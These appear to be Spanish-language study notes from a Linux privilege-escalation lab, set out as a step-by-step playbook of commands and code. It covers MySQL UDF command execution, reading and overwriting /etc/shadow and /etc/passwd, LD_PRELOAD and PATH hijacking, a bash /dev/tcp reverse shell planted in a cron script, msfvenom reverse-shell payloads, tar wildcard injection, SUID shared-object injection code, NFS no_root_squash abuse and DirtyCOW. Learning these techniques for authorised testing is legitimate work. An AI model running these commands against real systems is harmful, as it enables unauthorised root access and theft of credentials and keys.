# Técnicas de Escalada de Privilegios en Linux

---

## 1. Explotar Servicios

* Comprobar qué servicios corren como `root`:
  ```bash
  ps -U root -u root u
  ```
  *(Si nos interesa uno en concreto, usar `grep`. Ejemplo: iremos por `mysql`)*.

### MySQL (UDF - User Defined Functions)
* Muy usado, facilidad para obtener shell, muchas veces corre como `root`, acceso a archivos y permite cargar funciones definidas por el usuario (UDF).
* Buscaremos en **Exploit Database** (en esto se basa el ejemplo).
* Mirar el exploit y compilarlo. El código básicamente ejecuta un string en la shell del S.O.
* Entramos en MySQL:
  ```bash
  mysql -u root
  ```
* Dentro de MySQL ejecutamos:
  ```sql
  use mysql;
  create table foo(line blob); -- Tabla temporal con columna llamada line y tipo de datos blob
  insert into foo values(load_file('/home/user/tools/mysql-udf/raptor_udf2.so'));
  select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so'; -- Escribe en el directorio donde MySQL espera los plugins
  create function do_system returns integer soname 'raptor_udf2.so';
  select do_system('cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash');
  ```
* Salimos y ejecutamos la bash con privilegios:
  ```bash
  /tmp/rootbash -p
  ```

---

## 2. Permisos de Archivos Débiles

### Lectura en `/etc/shadow` (`readable /etc/shadow`)
* Básicamente, mirar el archivo `/etc/shadow` y usar **John the Ripper** para deshashearlo. En este caso, vamos por `root`:
  1. Identificar el hash.
  2. Ataque de fuerza bruta con `john`.
* Si se descubre la contraseña:
  ```bash
  su root
  ```

### Escritura en `/etc/shadow` (`write /etc/shadow`)
* Básicamente, sustituir la contraseña en `/etc/shadow`. *(Nota: `/etc/shadow` solo se puede cambiar por el usuario root, creo)*.
* Ejemplo generando el hash:
  ```bash
  mkpasswd -m sha-512 hola
  ```

### Escritura en `/etc/passwd` (`write /etc/passwd`)
* Lo mismo pero creando un nuevo usuario (ej. `newroot`) en el archivo `/etc/passwd`.
* Crear hash de contraseña y sustituirlo por la `x`.

---

## 3. Sudo

### Secuencias de escape de shell
* Enumerar los programas que `sudo` permite ejecutar al usuario:
  ```bash
  sudo -l
  ```
* **GTFOBins**: Lista de binarios donde se pueden eludir restricciones de seguridad en sistemas mal configurados.

### Variables de entorno (`env_keep`)
* Manipulación de variables de entorno heredadas al ejecutar `sudo -l`:
  * **`LD_PRELOAD`**: Carga una biblioteca compartida antes que cualquier otra $\rightarrow$ Permite inyección de código.
  * **`LD_LIBRARY_PATH`**: Especifica rutas prioritarias para buscar bibliotecas compartidas $\rightarrow$ Redirección a versión maliciosa.

#### Técnica 1: `LD_PRELOAD`
```bash
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /home/user/tools/sudo/preload.c
sudo LD_PRELOAD=/tmp/preload.so apache2
```
**Explicación:**
1. Crea biblioteca maliciosa: `-shared` (genera el `.so` / *Shared Object*), `-fPIC` (genera código independiente de posición), `-nostartfiles` (no incluye código de inicio de programa).
2. La biblioteca maliciosa se carga antes del `main()`.

#### Técnica 2: `LD_LIBRARY_PATH`
1. Ver las bibliotecas usadas por el programa:
   ```bash
   ldd /usr/sbin/apache2
   ```
2. Compilar biblioteca maliciosa con el mismo nombre que una biblioteca real:
   ```bash
   gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
   ```
3. Ejecutar priorizando nuestra ruta:
   ```bash
   sudo LD_LIBRARY_PATH=/tmp apache2
   ```
   *(Prioriza la versión compartida sobre la original)*.

---

## 4. Trabajos de Cron (Cron Jobs)

* **Cron**: Scripts que los usuarios programan para ejecutar en momentos/intervalos específicos. Situado en `/etc/crontab`.

### Permisos de archivos
* Buscamos archivos cron o scripts ejecutados por cron que sean editables por cualquier usuario.
* Podemos editar el archivo agregando una reverse shell (ejemplo):
  ```bash
  bash -i >& /dev/tcp/IP_atacante/4444 0>&1
  ```
* Ponemos nuestra máquina a la escucha:
  ```bash
  nc -nvlp 4444
  ```

### Variables de entorno `PATH`
* Revisamos el `PATH` en `cat /etc/crontab`. Si empieza en `/home/user` $\rightarrow$ busca primero ahí y no en `/usr/bin`.
* Creamos un archivo ejecutable con el mismo nombre que el comando ejecutado por cron (ej. `overwrite.sh`) y se ejecutará en lugar del original:
  ```bash
  #!/bin/bash
  cp /bin/bash /tmp/rootbash
  chmod +xs /tmp/rootbash
  ```
* Se le otorgan permisos de ejecución:
  ```bash
  chmod +x /home/user/overwrite.sh
  ```
* Una vez ejecutado el cron, obtenemos root:
  ```bash
  /tmp/rootbash -p
  ```

### Wildcards (`*`) $\rightarrow$ Ataque de inyección de opciones
* Vulnerabilidad en el comodín `*`. Buscamos scripts como:
  ```bash
  cat /usr/local/bin/compress.sh
  ```
  *(Es un script que comprime cosas. Nos interesa la línea `tar czf /tmp/backup.tar.gz *`)*.
* Visitamos **GTFOBins** (apartado `tar`) y vemos la forma de explotarlo.
* Usamos `msfvenom` para crear el payload `shell.elf`:
  ```bash
  msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP_propia LPORT=4444 -f elf -o shell.elf
  ```
* Creamos los archivos con los nombres de las opciones indicadas en GTFOBins (ej. `--checkpoint=1` y `--checkpoint-action=exec=shell.elf`) y pasamos `shell.elf` de nuestro Kali a la víctima (`scp`, `wget`...).
* Damos permisos de ejecución (`chmod +x`) y ponemos a la escucha nuestra máquina (`nc -nvlp 4444`).

---

## 5. SUID / SGID

### Exploits conocidos
* Encontrar todos los ejecutables SUID/SGID:
  ```bash
  find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2>/dev/null
  ```
  *(También valdría: `find / -perm -4000 -type f 2>/dev/null`)*.
* Comparar resultados en **Exploit-DB** (ejemplo: probamos `exim-4.84-3`. Básicamente, copiar el script, dar permisos y ejecutar).

### Inyección de objetos compartidos (Shared Object Injection)
* Ataque a `/usr/local/bin/suid-so` $\rightarrow$ Al ejecutarlo, solo muestra una barra de progreso.
* Usamos `strace` para ver qué archivos intenta abrir el binario:
  ```bash
  strace /usr/local/bin/suid-so 2>&1 | grep -iE "open|access|no such file"
  ```
* Observamos en la salida:
  ```text
  access("/home/user/.config/libcalc.so", F_OK) = -1 ENOENT (No such file or directory)
  ```
  $\rightarrow$ Intenta cargar un objeto compartido que no existe (**Oportunidad**).
* Creamos el directorio y compilamos nuestro propio `.so` malicioso:
  ```bash
  mkdir /home/user/.config
  gcc -shared -fPIC -o /home/user/.config/libcalc.so /home/user/tools/suid/libcalc.c
  ```
* *(Nota: Podría crearlo de 0 con el siguiente código en C)*:
  ```c
  static void inject() __attribute__((constructor));

  void inject() {
      setuid(0);
      system("/bin/bash -p");
  }
  ```
* Ejecutamos el binario original para obtener root:
  ```bash
  /usr/local/bin/suid-so
  ```

### Variables de entorno (`PATH`)
* Buscamos binarios SUID:
  ```bash
  find / -perm -4000 -type f 2>/dev/null
  ```
* Inspeccionamos qué comandos externos se ejecutan (buscamos comandos sin ruta absoluta: `cp`, `ls`, `service`...):
  ```bash
  strings /usr/local/bin/suid-env
  ```
  *Observamos que `/usr/local/bin/suid-env` ejecuta `service apache2 start`*.
* Creamos un ejecutable `service.c`:
  ```c
  int main() {
      setuid(0);
      system("/bin/bash -p");
  }
  ```
* Lo compilamos como un ejecutable:
  ```bash
  gcc -o service /home/user/tools/suid/service.c
  ```
* Manipulamos el `PATH` (el sistema ahora busca en el directorio actual `.` antes que en las rutas estándar):
  ```bash
  PATH=.:$PATH /usr/local/bin/suid-env
  ```

### Abusando de Shell Features (#1) $\rightarrow$ Shellshock / Funciones exportadas
* Analizamos `/usr/local/bin/suid-env2` (es igual que `suid-env` excepto porque usa la ruta completa `/usr/sbin/service` en lugar del `PATH`).
* **En Bash menor a `4.2-048`**: Puedes exportar funciones con nombres similares a rutas de archivos.
* Creamos una función de shell llamada `/usr/sbin/service`:
  ```bash
  function /usr/sbin/service { /bin/bash -p; }
  export -f /usr/sbin/service
  /usr/local/bin/suid-env2
  ```

### Abusando de Shell Features (#2) $\rightarrow$ Modo depuración (`PS4`)
* **¡En Bash `4.4` y superior no funcionará!**
* Usamos `env -i` (limpia el entorno) junto con `SHELLOPTS=xtrace` (fuerza a bash a entrar en modo depuración) y `PS4` (cada línea ejecutada se evalúa):
  ```bash
  env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash)' /usr/local/bin/suid-env2
  ```
* Ejecutamos la shell con privilegios:
  ```bash
  /tmp/rootbash -p
  ```

---

## 6. Contraseñas y Claves

### Archivos de Historia
* Un usuario escribe la contraseña por error en la línea de comandos:
  ```bash
  cat ~/.*history | less
  ```

### Archivos de Configuración (`config`)
* Los archivos de configuración a menudo contienen contraseñas en texto plano:
  ```bash
  ls /home/user
  cat /home/user/myvpn.ovpn
  su root
  ```

### Claves SSH
* Es posible que existan copias de seguridad sin asegurar correctamente:
  ```bash
  ls -la /
  ```
* Del resultado, revisamos directorios ocultos como `/.ssh`:
  ```bash
  ls -l /.ssh
  ```
* Leer la clave privada y luego usarla para conectarse creando un nuevo archivo en nuestra máquina y otorgando permisos `600` (`chmod 600 root_key`):
  ```bash
  ssh -i root_key -oPubkeyAcceptedKeyTypes=+ssh-rsa -oHostKeyAlgorithms=+ssh-rsa root@IP
  ```
  *(Nota en el apunte: "Este no va", revisar sintaxis o versión de SSH si da error)*.

---

## 7. NFS (Network File System)

* Los archivos creados a través de NFS heredan el ID del usuario remoto.
* Revisamos la configuración de exportación en la víctima:
  ```bash
  cat /etc/exports
  ```
* Buscamos que tenga la opción **`no_root_squash`** $\rightarrow$ Permite crear archivos como `root` con SUID desde una máquina remota.
* **En mi Kali:**
  ```bash
  sudo su
  mkdir /tmp/nfs
  mount -o rw,vers=3 IP_Victima:/tmp /tmp/nfs
  msfvenom -p linux/x86/exec CMD="/bin/bash -p" -f elf -o /tmp/nfs/shell.elf
  chmod +xs /tmp/nfs/shell.elf
  ```
* **En la víctima:**
  ```bash
  /tmp/shell.elf
  ```

---

## 8. Explotación de Kernel

* $\rightarrow$ *Puede dejar el sistema en un estado inestable o inseguro*.
* Uso de enumeradores de exploits:
  ```bash
  perl /home/user/tools/kernel-exploits/linux-exploit-suggester-2/linux-exploit-suggester-2.pl
  ```
* Ejemplo clásico (**DirtyCOW**):
  ```bash
  gcc -pthread /home/user/tools/kernel-exploits/dirtycow/cow.c -o cow
  ./cow
  /usr/bin/passwd
  ```

---

## 9. Scripts de Enumeración (Escalada de Privilegios)

Dentro de la máquina suelen quedar o podemos subir 3 scripts principales:
1. **LinEnum**: Lista toda la información necesaria previamente para aplicar la escalada con los otros métodos.
2. **LSE** (*Linux Smart Enumeration*).
3. **LinPEAS** (*Linux Privilege Escalation Awesome Script*).